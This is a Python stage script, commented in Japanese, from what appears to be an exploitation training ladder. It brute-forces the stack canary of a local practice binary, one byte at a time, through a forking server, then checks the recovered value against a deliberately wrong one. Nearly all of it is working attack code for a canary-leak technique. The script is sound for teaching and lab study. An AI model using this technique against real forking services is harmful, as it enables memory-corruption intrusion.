"""exploit_fork.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""fork サーバで canary を1バイトずつ総当たりする（x64 / qemu 越し）。aarch64 の Lv13 と対。

題材は `hello_fork`（既定の防御 = canary 有効・PIE 有効・NX・Full RELRO のまま）。
1 レコードごとに fork して子で `memcpy` するので、**カナリアは子ごとに同じ値**になる。
だから「間違えば SIGABRT / 当たれば正常終了」という1ビットだけで1バイトずつ確定できる。

入力は「長さ 2 バイト（LE） + 本体」のバイナリ形式。テキスト行だと NUL で切れて
カナリアを書けないため。子の `child ok` は canary 検査より前に出るので判定に使わない。
使うのは親が出す `child exit 0` / `child signal 6`。

LSB は 0x00 と分かっているので 7 バイト × 平均 128 回 ≈ 900 fork。最後に
「回収した値で通る」「わざと間違えると SIGABRT」の両方を確かめる（対照実験）。
"""




BIN = "hello_fork"
# buf[64] だが、この x64 ビルドでは gcc が `sub rsp, 0x60` として
# buf を rbp-0x50 に置き、canary は rbp-0x8。あいだに 8 バイトの詰め物が入るので
# 「buf から canary まで」は 72 バイト（objdump で確認）。64 ではない。
BUF = 72
MAX_FORKS = 4000


class Server:
    def __init__(self):
        self.io = spawn(BIN, no_aslr=False)
        self.forks = 0

    def ask(self, payload: bytes):
        """1 レコード送って、親が出す判定行を返す。時間切れ・切断は None。

        以前は時間切れを b"" で返し、呼び出し側が「その推測は外れ」と同じ扱いに
        していた。1回の遅延で当たり値を飛ばすだけでなく、遅れて届いた
        `child exit 0` を次の推測への応答として読むと**偽の当たり**を確定し得る。
        時間切れは判定不能として扱い、総当たりを止める。
        """
        self.io.send(len(payload).to_bytes(2, "little") + payload)
        self.forks += 1
        while True:
            try:
                line = self.io.recvline(timeout=15)
            except EOFError:
                return None
            if not line:
                return None
            if line.startswith((b"child signal", b"child exit")):
                return line.strip()

    def close(self):
        self.io.close()


def main():
    srv = Server()
    known = b"\x00"                     # canary の LSB は 0x00
    tries = []

    for _ in range(7):
        hit = None
        for guess in range(256):
            if srv.forks > MAX_FORKS:
                break
            ans = srv.ask(b"A" * BUF + known + bytes([guess]))
            if ans is None:
                print("fork サーバが応答しない（時間切れ／切断）。判定を続けない")
                srv.close()
                return 1
            if ans == b"child exit 0":
                hit = guess
                tries.append(guess + 1)
                break
        if hit is None:
            print("canary を確定できなかった")
            srv.close()
            return 1
        known += bytes([hit])

    print(f"canary={known.hex()} 試行={tries} 合計={sum(tries)} fork={srv.forks}")

    good_ans = srv.ask(b"A" * BUF + known)
    bad_ans = srv.ask(b"A" * BUF + b"\x00" + b"\xff" * 7)
    if good_ans is None or bad_ans is None:
        print("対照実験で fork サーバが応答しない")
        srv.close()
        return 1
    good = good_ans == b"child exit 0"
    bad = bad_ans == b"child signal 6"
    print(f"回収した値で通す={good} / わざと間違えると SIGABRT={bad} fork={srv.forks}")
    srv.close()

    if good and bad:
        print(stage_marker(13))
        return 0
    return 1


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # 判定を返していない main は失敗扱い（以前は成功にしていた）
        log.failure("main() が成否を返していない（run() が判定できない）")
        return False
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
